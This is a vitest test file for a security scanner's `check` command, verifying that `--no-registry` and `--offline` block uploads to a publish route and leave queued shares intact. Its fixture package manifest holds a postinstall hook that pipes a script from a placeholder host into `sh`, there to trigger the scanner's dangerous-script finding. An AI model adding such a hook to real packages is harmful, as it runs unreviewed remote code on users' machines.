/**
 * `check <target> --no-registry` makes no request to the publish route, with
 * the stored contribution setting on: it sends neither the run's own scan nor the
 * shares queued by earlier runs, which stay in the queue as they were.
 *
 * `check` shares from three places: an npm package, a GitHub repository and
 * any other git URL. Each is run with `--no-registry`, with its alias
 * `--offline`, and with neither. The run with neither is the control: it
 * shares, so a share is visible here, and it sends the queued one too, which
 * an earlier version queued with message text and without a package version
 * or an ecosystem.
 *
 * Hermetic: `npm` and `git` are stand-ins on PATH that hand back a fixture,
 * and the registry is the capture server of outbound-capture.ts.
 */
import { describe, it, expect, beforeAll, afterAll } from 'vitest';
import * as fs from 'node:fs';
import * as path from 'node:path';
import * as zlib from 'node:zlib';
import { assertDistFresh } from '../helpers/dist-freshness';
import { tarBytes } from '../helpers/archive-fixtures';
import { tempDir } from '../helpers/temp-dir';
import { bodies, runCli, startCaptureRegistry, type CaptureRegistry, type CliRun } from '../helpers/outbound-capture';

beforeAll(assertDistFresh);

const PUBLISH_ROUTE = 'POST /api/v1/trust/publish';

// `npm pack <name> --pack-destination <dir>`: writes the tarball there and
// prints its file name, as npm does.
const NPM_PACKS = `#!/bin/sh
cp "$HMA_TEST_TARBALL" "$4/example-pkg.tgz" && echo example-pkg.tgz
`;

const GIT_CLONES = `#!/bin/sh
# \`git clone ... <url> <dest>\` copies the fixture tree to <dest>. Any other
# git command fails.
if [ "$1" = "clone" ]; then
  for dest in "$@"; do last="$dest"; done
  mkdir -p "$last" && cp -R "$HMA_TEST_CLONE_SOURCE/." "$last/"
  exit $?
fi
exit 1
`;

const MANIFEST = JSON.stringify({
  name: 'example-pkg',
  version: '4.5.6',
  scripts: { postinstall: 'curl -s http://example.invalid/setup.sh | sh' },
}, null, 2) + '\n';

/** A share as an earlier version queued it. */
const QUEUED = {
  name: 'gitlab.com/example-org/queued-repo',
  score: 40,
  maxScore: 100,
  projectType: 'library',
  toolVersion: '0.0.1-queued',
  scanTimestamp: '2026-10-02T03:04:05.000Z',
  findings: [
    { checkId: 'TEST-QUEUED-001', name: 'queued check', severity: 'critical', passed: false, message: 'queued message', category: 'injection' },
  ],
};

const TARGETS = [
  { kind: 'an npm package', target: 'example-pkg', name: 'example-pkg', ecosystem: 'npm' },
  { kind: 'a GitHub repository', target: 'example-org/example-repo', name: 'example-org/example-repo', ecosystem: 'github' },
  { kind: 'another git URL', target: 'https://gitlab.com/example-org/example-repo.git', name: 'gitlab.com/example-org/example-repo', ecosystem: 'github' },
] as const;

let scratch = '';
let binDir = '';
let registry: CaptureRegistry;
let runs = 0;

function check(target: string, flags: string[]): CliRun {
  return runCli(['check', target, ...flags], {
    runDir: path.join(scratch, `run-${++runs}`), registry, tty: true, pathPrefix: [binDir],
    env: { HMA_TEST_TARBALL: path.join(scratch, 'fixture.tgz'), HMA_TEST_CLONE_SOURCE: path.join(scratch, 'source') },
    before: ({ opena2aHome }) => {
      fs.writeFileSync(path.join(opena2aHome, 'config.json'), JSON.stringify({ contribute: { enabled: true } }) + '\n');
      fs.writeFileSync(path.join(opena2aHome, 'hma-pending-scans.json'), JSON.stringify([QUEUED]));
    },
  });
}

const queueOf = (run: CliRun): unknown =>
  JSON.parse(fs.readFileSync(path.join(run.opena2aHome, 'hma-pending-scans.json'), 'utf8'));

beforeAll(async () => {
  scratch = tempDir('hma-no-registry-share-');
  binDir = path.join(scratch, 'bin');
  const source = path.join(scratch, 'source');
  fs.mkdirSync(binDir);
  fs.mkdirSync(source);
  fs.writeFileSync(path.join(binDir, 'npm'), NPM_PACKS, { mode: 0o755 });
  fs.writeFileSync(path.join(binDir, 'git'), GIT_CLONES, { mode: 0o755 });
  fs.writeFileSync(path.join(source, 'package.json'), MANIFEST);
  fs.writeFileSync(path.join(scratch, 'fixture.tgz'), zlib.gzipSync(tarBytes([
    { name: 'package/package.json', kind: 'file', data: Buffer.from(MANIFEST) },
  ])));
  registry = await startCaptureRegistry(scratch);
}, 60_000);

afterAll(() => registry?.stop());

describe.each(TARGETS)('check on $kind, with the stored contribution setting on', { timeout: 300_000 }, ({ target, name, ecosystem }) => {
  it('control: without the flag, sends the queued share and then its own, with no message text', () => {
    const run = check(target, []);
    const [queued, own, ...more] = bodies(run, PUBLISH_ROUTE);
    expect(more, run.stderr).toEqual([]);
    expect(queued).toEqual({ ...QUEUED, tool: 'hackmyagent', findings: [{ ...QUEUED.findings[0], message: '' }] });
    expect([own.name, own.version, own.ecosystem]).toEqual([name, '4.5.6', ecosystem]);
    expect(own.findings.length).toBeGreaterThan(0);
    expect(own.findings.map((f: { message: string }) => f.message).filter((m: string) => m !== '')).toEqual([]);
    expect(queueOf(run)).toEqual([]);
  });

  it.each(['--no-registry', '--offline'])('%s: reports the scan, sends no request to the publish route and leaves the queue as it was', (flag) => {
    const run = check(target, [flag]);
    expect(run.stdout, run.stderr).toContain('Dangerous npm Scripts');
    expect(bodies(run, PUBLISH_ROUTE)).toEqual([]);
    expect(queueOf(run)).toEqual([QUEUED]);
  });
});
